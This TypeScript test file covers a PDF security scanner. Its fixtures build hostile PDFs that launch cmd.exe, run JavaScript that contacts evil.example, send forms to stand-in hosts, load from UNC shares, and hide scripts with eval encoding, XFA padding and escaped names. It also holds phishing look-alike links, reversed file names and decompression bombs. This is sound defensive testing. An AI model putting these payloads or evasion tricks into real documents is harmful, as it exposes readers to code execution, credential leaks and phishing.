import { PDFDict, PDFDocument, PDFHexString, PDFName, PDFRef, PDFString } from '@cantoo/pdf-lib';
import { renderMessage, type TFile } from '@tiffin/core';
import { describe, expect, it } from 'vitest';
import { letterheadLimits } from '../../../apps/web/src/lib/studios/pdf-tools';
import { loadPdf } from '../src/lib/pdf';
import { inspectActions, type Link, type Report } from '../src/security/pdf/actions';
import { looks, said, signsIn, TELLING } from '../src/security/pdf/links';
import { openForCheck } from '../src/security/pdf/open';
import { samplePdf } from '../src/security/pdf/sample';
import { meaning } from '../src/security/pdf/scripts';

const n = PDFName.of;
const text = (own: string) => PDFString.of(own.replace(/[()\\]/g, '\\$&'));
const bytes = (own: string) => Uint8Array.from(own, (letter) => letter.charCodeAt(0));
const js = (code: string) => ({ S: 'JavaScript', JS: text(code) });
const web = (address: string) => ({ S: 'URI', URI: text(address) });
type Own = Record<string, unknown> | unknown[];

async function paper(pages = 1) {
	const doc = await PDFDocument.create({ updateMetadata: false });
	for (let i = 0; i < pages; i++) doc.addPage([600, 800]);
	const obj = (own: Own) => doc.context.obj(own as never) as unknown as PDFDict;
	return { doc, obj, ref: (own: Own) => doc.context.register(obj(own)) };
}
/** As a file, and read again. */
async function look(doc: PDFDocument, more = ''): Promise<Report> {
	const own = await doc.save({ addDefaultPage: false });
	const file = new Uint8Array([...own, ...bytes(more)]);
	return inspectActions(await loadPdf(file, 'a.pdf'), file);
}
const ids = ({ signs }: Report) => signs.map(({ id }) => id);

describe('a PDF by itself', () => {
	it.each<[string, Own, object, string[]]>([
		['starts a program', { S: 'Launch', Win: { F: text('cmd.exe'), P: text('/c dir') } }, { kind: 'program', text: 'cmd.exe /c dir' }, ['program']],
		['opens a file with one', { S: 'Launch', F: { Type: 'Filespec', F: text('setup.exe'), UF: PDFHexString.fromText('sétup.exe') } }, { kind: 'program', text: 'sétup.exe' }, ['program']],
		['opens a web page', web('https://evil.example/x'), { kind: 'web', text: 'https://evil.example/x' }, ['opens']],
		['sends the form', { S: 'SubmitForm', F: { FS: 'URL', F: text('https://evil.example/form') } }, { kind: 'send', text: 'https://evil.example/form' }, ['sends']],
		['fills in the form', { S: 'ImportData', F: text('data.fdf') }, { kind: 'fill', text: 'data.fdf' }, []],
		['opens another PDF', { S: 'GoToR', F: text('next.pdf') }, { kind: 'file', text: 'next.pdf' }, []],
		// Windows then tells that computer who you are.
		['opens one from another computer', { S: 'GoToR', F: text('\\\\192.0.2.7\\share\\a.pdf') }, { kind: 'file', text: '\\\\192.0.2.7\\share\\a.pdf' }, ['server']],
		['opens one that’s inside', { S: 'GoToE', T: { R: 'C', N: text('inner.pdf') } }, { kind: 'inside', text: 'inner.pdf' }, []],
		['runs a script', js('app.alert("Hi");'), { kind: 'script', text: 'app.alert("Hi");', script: { can: ['message'] } }, []],
		['contacts the internet with a script', js('app.launchURL("https://evil.example/")'), { kind: 'script', script: { can: ['net'], addresses: ['https://evil.example/'] } }, ['net']],
		['opens a file inside with a script', js('this.exportDataObject({ cName: "a", nLaunch: 2 });'), { kind: 'script', script: { can: ['file'] } }, ['hands']]
	])('%s', async (_, action, expected, signs) => {
		const { doc, ref } = await paper();
		doc.catalog.set(n('OpenAction'), ref(action));
		const report = await look(doc);
		expect(report.actions).toMatchObject([{ when: 'open', count: 1, places: [{ page: null, name: '' }], ...expected }]);
		expect(ids(report)).toEqual(signs);
	});

	it('does one thing after another, also in a circle', async () => {
		const { doc, obj, ref } = await paper();
		const code = doc.context.register(doc.context.flateStream('app.beep(0);\r\nprint();'));
		const first = ref({ S: 'GoTo', D: [0, 'Fit'], Next: { S: 'JavaScript', JS: code, Next: [js('app.alert(2)'), web('https://x.example/')] } });
		const last = obj({ ...js('app.alert(3)'), Next: first });
		doc.catalog.set(n('OpenAction'), first);
		doc.catalog.set(n('AA'), obj({ WC: last, WS: js('app.alert(4)'), DP: js('app.alert(5)') }));
		const { actions } = await look(doc);
		expect(actions.map(({ when, kind, text: own }) => `${when} ${kind} ${own}`)).toEqual(['open script app.beep(0);\nprint();', 'open script app.alert(2)', 'open web https://x.example/', 'print script app.alert(5)', 'save script app.alert(4)', 'close script app.alert(3)', ...['script app.beep(0);\nprint();', 'script app.alert(2)', 'web https://x.example/'].map((own) => `close ${own}`)]);
	});

	it('does all that follows each time', async () => {
		const { doc, obj, ref } = await paper(2);
		const both = ref({ S: 'GoTo', D: [0, 'Fit'], Next: js('app.launchURL("https://evil.example/")') });
		doc.getPage(0).node.set(n('Annots'), obj([{ Type: 'Annot', Subtype: 'Link', Rect: [0, 0, 9, 9], A: both }]));
		doc.getPage(1).node.set(n('AA'), obj({ O: both }));
		const report = await look(doc);
		expect(report.actions).toMatchObject([{ when: 'page', places: [{ page: 2 }] }, { when: 'click', places: [{ page: 1 }] }]);
		expect(ids(report)).toEqual(['net']);
	});

	it('isn’t confused by names that mean something in JavaScript', async () => {
		const { doc, obj } = await paper();
		const odd = (own: string) => ({ S: own, JS: text('1'), F: text('a'), URI: text('b'), Next: { S: 'toString', F: text('c') } });
		doc.catalog.set(n('OpenAction'), obj(odd('constructor')));
		doc.catalog.set(n('AA'), obj({ WC: odd('__proto__'), WS: odd('hasOwnProperty') }));
		// Short for /Filter, where others write /FlateDecode.
		doc.context.register(doc.context.stream('x', { F: 'Fl' }));
		expect(await look(doc)).toMatchObject({ actions: [], links: [], signs: [] });
	});

	it('has scripts of its own, and for its pages', async () => {
		const { doc, obj } = await paper(3);
		doc.addJavaScript('Totals', 'var total = 0;');
		doc.getPage(1).node.set(n('AA'), obj({ O: js('app.alert("page")'), C: web('https://x.example/') }));
		const report = await look(doc);
		expect(report.actions).toMatchObject([{ when: 'open', places: [{ page: null, name: 'Totals' }] }, { when: 'page', kind: 'script', places: [{ page: 2, name: '' }] }, { when: 'page', kind: 'web', places: [{ page: 2 }] }]);
		expect(ids(report)).toEqual(['opens']);
	});

	it('takes what it shows from another computer', async () => {
		const { doc } = await paper();
		const stream = doc.context.stream('', { F: text('\\\\192.0.2.7\\x\\page.bin') });
		doc.getPage(0).node.set(n('Contents'), doc.context.register(stream));
		const report = await look(doc);
		expect(report.actions).toMatchObject([{ kind: 'load', when: 'page', text: '\\\\192.0.2.7\\x\\page.bin' }]);
		expect(ids(report)).toEqual(['server']);
	});

	it('keeps something that nothing leads to', async () => {
		const { doc, ref } = await paper();
		doc.catalog.set(n('Extra'), ref({ Own: [js('app.alert("there")')] }));
		expect((await look(doc)).actions).toMatchObject([{ when: 'loose', text: 'app.alert("there")' }]);
	});
});

describe('when somebody clicks or types', () => {
	it('knows fields by their whole names', async () => {
		const { doc, obj, ref } = await paper();
		const field = (own: object) => ref({ Type: 'Annot', Subtype: 'Widget', Rect: [0, 0, 50, 20], ...own });
		const group = ref({ T: text('Order') });
		const button = field({ T: text('Send'), A: { S: 'SubmitForm', F: { FS: 'URL', F: text('http://collect.example/') } } });
		const price = field({ T: PDFHexString.fromText('Preis €'), Parent: group, AA: { F: js('AFNumber_Format(2, 0, 0, 0, "€", true);'), K: js('AFNumber_Keystroke(2, 0, 0, 0, "€", true);'), E: js('app.alert("over")') } });
		doc.context.lookup(group, PDFDict).set(n('Kids'), obj([price]));
		doc.getPage(0).node.set(n('Annots'), obj([button, price]));
		doc.catalog.set(n('AcroForm'), obj({ Fields: [button, group, ref({ T: text('Unseen'), AA: { C: js('event.value = 1;') } })] }));
		const report = await look(doc);
		expect(report.actions.map(({ when, kind, script, places: [place] }) => [when, kind, script?.can.join(), place!.page, place!.name])).toEqual([
			['over', 'script', 'message', 1, 'Order.Preis €'], ['type', 'script', 'fields', 1, 'Order.Preis €'], ['type', 'script', 'fields', 1, 'Order.Preis €'], ['type', 'script', 'fields', null, 'Unseen'], ['click', 'send', undefined, 1, 'Send']
		]);
		// Sending a form with a button is what forms are for.
		expect(report.signs).toEqual([]);
	});

	it('reads forms in XML', async () => {
		const { doc, obj } = await paper();
		const xml = `<xdp:xdp xmlns:xdp="http://ns.adobe.com/xdp/"><config><script><runScripts>server</runScripts></script></config><template><event activity="initialize"><script contentType="application/x-javascript">app.launchURL("https://evil.example/?a=1&amp;b=2")</script></event><calculate><script>A + B</script></calculate><event activity="click"><submit target="https://collect.example/"/><script><![CDATA[if (1 < 2) app.alert("x")]]></script></event><script/></template></xdp:xdp>`;
		doc.catalog.set(n('AcroForm'), obj({ Fields: [], XFA: [text('template'), doc.context.register(doc.context.flateStream(xml, { Type: 'EmbeddedFile' }))] }));
		const report = await look(doc);
		expect(report.actions.map(({ when, kind, text: own }) => `${when} ${kind} ${own}`)).toEqual(['open script app.launchURL("https://evil.example/?a=1&b=2")', 'open script A + B', 'click send https://collect.example/', 'click script if (1 < 2) app.alert("x")']);
		expect([ids(report), report.files]).toEqual([['net'], []]);
	});

	const evil = 'app.launchURL("https://evil.example/")';
	const opens = (script: string) => `<template><event activity="initialize">${script}</event></template>`;
	const wide = (own: string, big: boolean) => {
		const bytes = Buffer.from(own, 'utf16le');
		return new Uint8Array(big ? bytes.swap16() : bytes);
	};
	const halves = <T extends string | Uint8Array>(own: T, at: number): T[] => [own.slice(0, at) as T, own.slice(at) as T];
	it.each<[string, (string | Uint8Array)[], string[]]>([
		['a long tag', [opens(`<script x="${'a'.repeat(3000)}">${evil}</script>`)], ['net']],
		['a long event', [`<template><event x="${'a'.repeat(3000)}" activity="initialize"><script>${evil}</script></event></template>`], ['net']],
		['a > in a value', [`<template><event name=">" activity="initialize"><script>${evil}</script></event></template>`], ['net']],
		['an unusual prefix', [`<a-b.ü:event activity="initialize"><a-b.ü:script>${evil}</a-b.ü:script></a-b.ü:event>`], ['net']],
		['the end of a tag in its code', [opens(`<script><![CDATA[var a = "</b>"; ${evil}]]></script>`)], ['net']],
		['a comment before its code', [opens(`<script><!-- </script> -->${evil}</script>`)], ['net']],
		['a comment in its code', [opens(`<script>app.launch<!-- -->URL("https://evil.example/")</script>`)], ['net']],
		['another tag in its code', [opens(`<script><x/>${evil}</script>`)], ['net']],
		['2 MB of nothing before its code', [opens(`<script>${' '.repeat(2_000_000)}${evil}</script>`)], ['net']],
		['a check that runs at the start', [`<template><validate><script>${evil}</script></validate></template>`], ['net']],
		['a tag in two pieces', halves(opens(`<script>${evil}</script>`), 52), ['net']],
		['two letters for each, without a mark', halves(wide(opens(`<script>${evil}</script>`), false), 61), ['net']],
		['the same the other way round', [wide(opens(`<script>${evil}</script>`), true)], ['net']],
		['2 MB of nothing in its code', [opens(`<script>1;${' '.repeat(2_000_000)}${evil}</script>`)], ['unseen']],
		['a list of entities', [`<!DOCTYPE svg [<!ENTITY e '${evil}'>]>`, opens('<script>&e;</script>')], ['unseen']],
		['too many pieces to read', [' '.repeat(21_000_000), opens(`<script>${evil}</script>`)], ['unseen']],
		['a page as text, which is nothing unusual', [opens('<script><![CDATA[var page = "<!DOCTYPE html><p>";]]></script>')], []]
	])('reads forms in XML with %s', async (_, pieces, signs) => {
		const { doc, obj } = await paper();
		doc.catalog.set(n('AcroForm'), obj({ Fields: [], XFA: pieces.flatMap((piece, i) => [text(`piece ${i}`), doc.context.register(doc.context.flateStream(piece as string))]) }));
		expect(ids(await look(doc))).toEqual(signs);
	});
});

describe('links', () => {
	const link = (rect: number[], action: object) => ({ Type: 'Annot', Subtype: 'Link', Rect: rect, A: action });

	it('are put together by address, with the largest first', async () => {
		const { doc, obj } = await paper(2);
		doc.catalog.set(n('URI'), obj({ Base: text('https://base.example/') }));
		doc.getPage(0).node.set(n('Annots'), obj([link([50, 50, 90, 70], web('https://fine.example/')), link([90, 20, 50, 10], web('terms'))]));
		// It reaches beyond the page, and its corners are the other way round.
		doc.getPage(1).node.set(n('Annots'), obj([link([900, 700, -50, 0], web('https://evil.example/x')), link([50, 50, 90, 70], web('https://fine.example/'))]));
		const report = await look(doc);
		expect(report.links.map(({ address, count, covers, on, places }) => [address, count, Math.round(covers * 1000) / 1000, on, places.map(({ page }) => page)])).toEqual([['https://evil.example/x', 1, 0.875, 2, [2]], ['https://fine.example/', 2, 0.002, 1, [1, 2]], ['https://base.example/terms', 1, 0.001, 1, [1]]]);
		expect(report.signs.map((sign) => renderMessage(sign.text))).toEqual(['One link covers most of page 2. Wherever somebody clicks there, evil[.]example opens.']);
		expect(report.actions).toEqual([]);
	});

	it('say one thing, and do another', async () => {
		const { doc, obj, ref } = await paper();
		doc.getPage(0).node.set(n('Annots'), obj([link([10, 10, 50, 20], web('https://evil.example/')), link([10, 50, 50, 60], web('https://picture.example/')), link([10, 90, 50, 99.6], web('https://bank.example/help'))]));
		const mark = ref({ Title: text('www.bank.example'), A: web('https://mark.example/') });
		doc.catalog.set(n('Outlines'), obj({ First: mark }));
		const { links } = await look(doc);
		const all = said(links, new Map([['1 10 10 50 20', 'Sign in at https://www.bank.example'], ['1 10 50 50 60', ''], ['1 10 90 50 100', 'bank.example']]));
		expect(all).toMatchObject([{ words: ['Sign in at https://www.bank.example'], lie: 'Sign in at https://www.bank.example' }, { words: [], lie: '' }, { words: ['bank.example'], lie: '' }, { words: ['www.bank.example'], lie: 'www.bank.example' }]);
		expect(signsIn(links, all).map((sign) => renderMessage(sign.text))).toEqual(['A link says “Sign in at https://www.bank.example”, but it opens evil[.]example.']);
		// Before the other engine has read the page.
		expect(said(links, new Map())[0]).toEqual({ words: null, lie: '', name: '', remarks: [] });
	});

	it('are marked where their address is odd', async () => {
		const at = (address: string): Link => ({ address, places: [], count: 1, covers: 0, on: null });
		// With a ! where it speaks against the whole PDF.
		const odd: [address: string, ...titles: string[]][] = [
			['javascript:alert(1)', 'A program, not an address!'], ['file:///C:/Windows/a.exe', 'It opens an app!'], ['file:///C:/plans/garden.pdf', 'It opens an app'],
			['https://xn--pypal-4ve.example/', 'Letters from another alphabet!', 'Looks like PayPal!'], ['https://sbi-kyc-update.in/', 'Looks like State Bank of India!'],
			['https://sbi.co.in@evil.example/', 'A name before an @!'], ['http://2130706433/login', 'An address in disguise!'], ['https://203.0.113.9/login', 'Numbers instead of a name!'],
			['https://e\u00advil.example/', 'Characters that can’t be seen!'], ['https://files.example/challan.apk', 'It downloads a program!'],
			['https://bit.ly/3xYz', 'A shortened link'], ['https://roses.github.io/', 'A page that anybody can make'], ['http://fine.example/a'], ['mailto:rose@fine.example'], ['tel:+911140000000'], ['terms']
		];
		const look = async (...addresses: string[]) => said(addresses.map(at), new Map(), await looks(addresses.map(at), new AbortController().signal));
		const all = await look(...odd.map(([address]) => address));
		expect(all.map(({ remarks }) => remarks.map(({ title, isTelling }) => renderMessage(title) + (isTelling ? '!' : '')))).toEqual(odd.map(([, ...titles]) => titles));
		// Should the link checker call them something else one day.
		const known = all.flatMap(({ remarks }) => remarks.filter(({ isTelling }) => isTelling).map(({ title }) => (typeof title === 'string' ? title : title.source)));
		expect(new Set(known)).toEqual(new Set([...TELLING, 'It opens an app']));
		expect(all.map(({ name }) => name).filter(Boolean)).toEqual(['pаypal.example']);
		const three = ['javascript:alert(1)', 'javascript:alert(2)', 'https://bit.ly/3xYz'];
		expect(signsIn(three.map(at), await look(...three)).map(({ title }) => title)).toEqual(['A program, not an address']);
	});
});

describe('files inside', () => {
	it('are listed once, wherever they’re named', async () => {
		const { doc, obj } = await paper(2);
		await doc.attach(bytes('MZ'), 'setup.exe');
		await doc.attach(bytes('hello'), 'résumé.txt', { creationDate: new Date(0) });
		const data = doc.context.register(doc.context.flateStream('x', { Type: 'EmbeddedFile' }));
		doc.getPage(1).node.set(n('Annots'), obj([{ Type: 'Annot', Subtype: 'FileAttachment', Rect: [0, 0, 9, 9], FS: { Type: 'Filespec', F: text('plan.docm'), EF: { F: data } } }, { Type: 'Annot', Subtype: 'FileAttachment', Rect: [0, 0, 9, 9], FS: text('elsewhere.pdf') }]));
		doc.context.register(doc.context.flateStream('alone', { Type: 'EmbeddedFile' }));
		const report = await look(doc);
		expect(report.files).toEqual([{ name: 'setup.exe', size: 2, runs: true, page: null }, { name: 'plan.docm', size: null, runs: true, page: 2 }, { name: 'résumé.txt', size: 5, runs: false, page: null }, { name: '', size: null, runs: false, page: null }]);
		expect(report.signs.map((sign) => renderMessage(sign.text))).toEqual(['Files inside it can run a program when somebody opens them: setup.exe, plan.docm']);
		expect([report.actions, report.unread]).toMatchObject([[{ kind: 'file', when: 'click', text: 'elsewhere.pdf', places: [{ page: 2 }] }], 0]);
	});

	it('show the end of their names', async () => {
		const { doc } = await paper();
		await doc.attach(bytes('x'), 'a.txt');
		const turned = PDFHexString.fromText('invoice\u202efdp.exe');
		doc.addJavaScript('\u200bstart', 'app.alert("\u202etxet");');
		await doc.flush();
		const [spec] = doc.context.enumerateIndirectObjects().map(([, own]) => own).filter((own): own is PDFDict => own instanceof PDFDict && own.has(n('EF')));
		spec!.set(n('UF'), turned);
		const report = await look(doc);
		expect([report.files, report.actions]).toMatchObject([[{ name: 'invoicefdp.exe', runs: true }], [{ text: 'app.alert("\\u202etxet");', places: [{ name: 'start' }] }]]);
	});

	it('are noticed behind the end of the PDF', async () => {
		const { doc } = await paper();
		expect(ids(await look(doc, '\nPK\x03\x04…'))).toEqual(['behind']);
		expect(ids(await look(doc, '\r\n\r\nMIME-Version: 1.0\r\n'))).toEqual(['behind']);
		expect(ids(await look(doc, '\n<script>'))).toEqual(['behind']);
		expect(ids(await look(doc, '\n\n\0\0\n% made by …\n'))).toEqual([]);
		expect(ids(await look(doc, '\n<!DOCTYPE html><html><body>Thank you for your order'))).toEqual([]);
	});
});

describe('scripts', () => {
	it('say what they can do by what they call', () => {
		for (const [code, can] of [
			['AFDate_FormatEx("dd/mm/yyyy");', ['fields']], ['AFNumber_Format(2);app.launchURL("https://x.example")', ['net', 'fields']],
			['this.importTextData("/c/x.txt")', ['file']], ['if (app.viewerVersion > 9) this.print();', ['print', 'look']], ['var total = 0;', []],
			['getField("a").display = display.hidden; app.response("Name?")', ['show', 'fields', 'message']]
		] as const) expect(meaning(code).can, code).toEqual(can);
	});

	it('are read through their encoding', () => {
		const code = 'app.launchURL("https://evil.example/2")';
		const numbers = [...code].map((letter) => letter.charCodeAt(0));
		for (const own of [`eval(String.fromCharCode(${numbers.join(', ')}))`, `eval(unescape("${numbers.map((letter) => `%u00${letter.toString(16)}`).join('')}"))`, `eval("${numbers.map((letter) => `\\x${letter.toString(16)}`).join('')}")`]) {
			const found = meaning(own);
			expect(found, own).toMatchObject({ can: ['net', 'hidden'], addresses: ['https://evil.example/2'] });
			expect(found.plain).toContain(code);
		}
		expect(meaning('var a = "ht" + "tps:/" + \'/\' + \'pieces.example/x\'; app.alert("100%");')).toMatchObject({ can: ['message'], plain: '' });
		expect(meaning('app.alert("ht" + "tps://pieces" + ".example/x")').addresses).toEqual(['https://pieces.example/x']);
	});

	it('that look for updates of Adobe’s program are no sign, unless they go elsewhere, too', async () => {
		const adobe = 'http://cgi.adobe.com/special/acrobat/update';
		const own = async (address: string, more = 'var a;', check = 'ADBE.Viewer_Value_New_Version_URL + ADBE.SYSINFO') => {
			const { doc } = await paper();
			doc.addJavaScript('!ADBE::0100_VersChkVars', `ADBE.Reader_Value_New_Version_URL = ADBE.Viewer_Value_New_Version_URL = "${address}";`);
			doc.addJavaScript('!ADBE::0200_VersChkCode_XFACheck', `if (app.viewerVersion < 9) this.getURL(ADBE.Reader_Value_New_Version_URL + ADBE.SYSINFO, false); else app.launchURL(${check}, true);`);
			doc.addJavaScript('more', more);
			return ids(await look(doc));
		};
		expect([await own(adobe), await own(adobe, 'app.launchURL("https://get.adobe.com/reader/");')]).toEqual([[], []]);
		// A library's home page in a comment, which nothing ever opens.
		expect(await own(adobe, '// http://library.example/crc32\nfunction crc32(text) {}')).toEqual([]);
		expect([await own('https://adobe.com.evil.example/'), await own(adobe, 'var a;', 'place')]).toEqual([['net'], ['net']]);
		// Put together from pieces, so that it can't be found.
		expect(await own(adobe, 'app.launchURL(["http:", "", "evil", "example"].join("/"));')).toEqual(['net']);
	});
});

describe('what can’t be seen', () => {
	const plain = (catalog: string, more = '') => bytes(`%PDF-1.4\n1 0 obj<</Type/Catalog/Pages 2 0 R${catalog}>>endobj\n2 0 obj<</Type/Pages/Kids[3 0 R]/Count 1>>endobj\n3 0 obj<</Type/Page/Parent 2 0 R/MediaBox[0 0 200 200]>>endobj\n${more}trailer<</Root 1 0 R/Size 9>>\n%%EOF\n`);
	const read = async (own: Uint8Array) => inspectActions(await loadPdf(own, 'a.pdf'), own);

	it('includes names that are written so that scanners miss them', async () => {
		const hidden = await read(plain('/Open#41ction 4 0 R', '4 0 obj<</S/J#61v#61Script/J#53(app.alert\\(1\\))>>endobj\n'));
		expect([ids(hidden), hidden.actions]).toMatchObject([['masked'], [{ when: 'open', text: 'app.alert(1)' }]]);
		expect(ids(await read(plain('/OpenAction 4 0 R/My#20Own#2FName 1/Colour#73 2', '4 0 obj<</S/JavaScript/JS(app.alert\\(1\\))>>endobj\n')))).toEqual([]);
	});

	it('is counted, and isn’t taken for nothing', async () => {
		const { doc, ref } = await paper();
		// Cut in the middle, where it would go on with another command.
		const code = Array.from({ length: 300 }, (_, i) => `app.alert(${(i * 7919) % 1000});`).join('');
		const whole = (doc.context.flateStream(code) as unknown as { contents: Uint8Array }).contents;
		doc.catalog.set(n('OpenAction'), ref({ S: 'JavaScript', JS: doc.context.register(doc.context.stream(whole.subarray(0, 200), { Filter: 'FlateDecode' })) }));
		doc.catalog.set(n('Names'), doc.context.obj({ EmbeddedFiles: { Names: [text('a.txt'), 1] } }));
		const report = await look(doc);
		expect([report.unread, report.actions[0]?.text.startsWith('app.alert(0);app.alert(919);'), ids(report)]).toEqual([2, true, ['unseen']]);
		const broken = await read(plain('', '4 0 obj<</S/JavaScript /JS(never closed>>endobj\n5 0 obj<</Type/ObjStm/N 1/First 4/Length 3/Filter/Nope>>stream\nabc\nendstream endobj\n'));
		expect([broken.unread > 0, broken.sealed, ids(broken)]).toEqual([true, true, ['unseen']]);
	});

	const file = (own: Uint8Array): TFile => ({ name: 'a.pdf', type: 'application/pdf', blob: new Blob([own as Uint8Array<ArrayBuffer>], { type: 'application/pdf' }) });
	it('opens with its password, and without one when none is needed', async () => {
		const locked = async (password: string | undefined, options: Parameters<PDFDocument['encrypt']>[0]) => {
			const { doc, ref } = await paper();
			doc.catalog.set(n('OpenAction'), ref(js('app.launchURL("https://evil.example/")')));
			doc.encrypt(options);
			const own = await doc.save();
			const opened = await openForCheck(file(own), new AbortController().signal, letterheadLimits, password);
			return opened && ids(inspectActions(opened.doc, own));
		};
		expect([await locked(undefined, { userPassword: 'one' }), await locked('two', { userPassword: 'one' }), await locked('one', { userPassword: 'one' }), await locked(undefined, { ownerPassword: 'one', userPassword: '' })]).toEqual([null, null, ['net'], ['net']]);
		await expect(openForCheck(file(bytes('%PDF-1.4 nothing else')), new AbortController().signal, letterheadLimits)).rejects.toThrow(/Couldn't read/);
	});
});

describe('hostile files', () => {
	it('end soon, however they loop and repeat', async () => {
		const { doc, obj, ref } = await paper(400);
		const long = doc.context.register(text('x'.repeat(2_000_000)));
		const again = PDFRef.of(9000);
		doc.context.assign(again, obj({ Kids: Array.from({ length: 3000 }, () => again), Names: Array.from({ length: 3000 }, () => again), First: again, Next: Array.from({ length: 3000 }, () => again), S: 'JavaScript', JS: long, T: long, Parent: again, A: again, AA: { K: again, O: again }, EF: { F: again }, Title: long, Rect: [0, 0, 600, 800], XFA: again }));
		const everywhere = ref(Array.from({ length: 20_000 }, () => again));
		for (const page of doc.getPages()) page.node.set(n('Annots'), everywhere);
		doc.catalog.set(n('Names'), obj({ JavaScript: again, EmbeddedFiles: again }));
		doc.catalog.set(n('AcroForm'), obj({ Fields: again, XFA: again }));
		doc.catalog.set(n('Outlines'), again);
		doc.catalog.set(n('OpenAction'), again);
		const began = performance.now();
		const report = await look(doc);
		expect([report.cut, ids(report).includes('unseen')]).toEqual([true, true]);
		expect(performance.now() - began).toBeLessThan(20_000);
	}, 40_000);

	it('can’t fill the memory with what they unpack', async () => {
		const { doc, obj } = await paper();
		const zeros = doc.context.flateStream(new Uint8Array(40_000_000).fill(32));
		const streams = Array.from({ length: 30 }, () => doc.context.register(doc.context.stream((zeros as unknown as { contents: Uint8Array }).contents, { Filter: 'FlateDecode' })));
		doc.catalog.set(n('Names'), obj({ JavaScript: { Names: streams.flatMap((stream, i) => [text(String(i)), { S: 'JavaScript', JS: stream }]) } }));
		const began = performance.now();
		expect((await look(doc)).unread).toBeGreaterThan(20);
		expect(performance.now() - began).toBeLessThan(20_000);
	}, 40_000);
});

it('shows with its example what it finds', async () => {
	const own = await samplePdf();
	const report = inspectActions(await loadPdf(own, 'a.pdf'), own);
	expect(ids(report)).toEqual(['runs', 'net', 'cover']);
	expect([report.actions.length, report.links.length, report.files, report.unread]).toEqual([1, 2, [{ name: 'invoice-4821.pdf.js', size: 36, runs: true, page: null }], 0]);
});
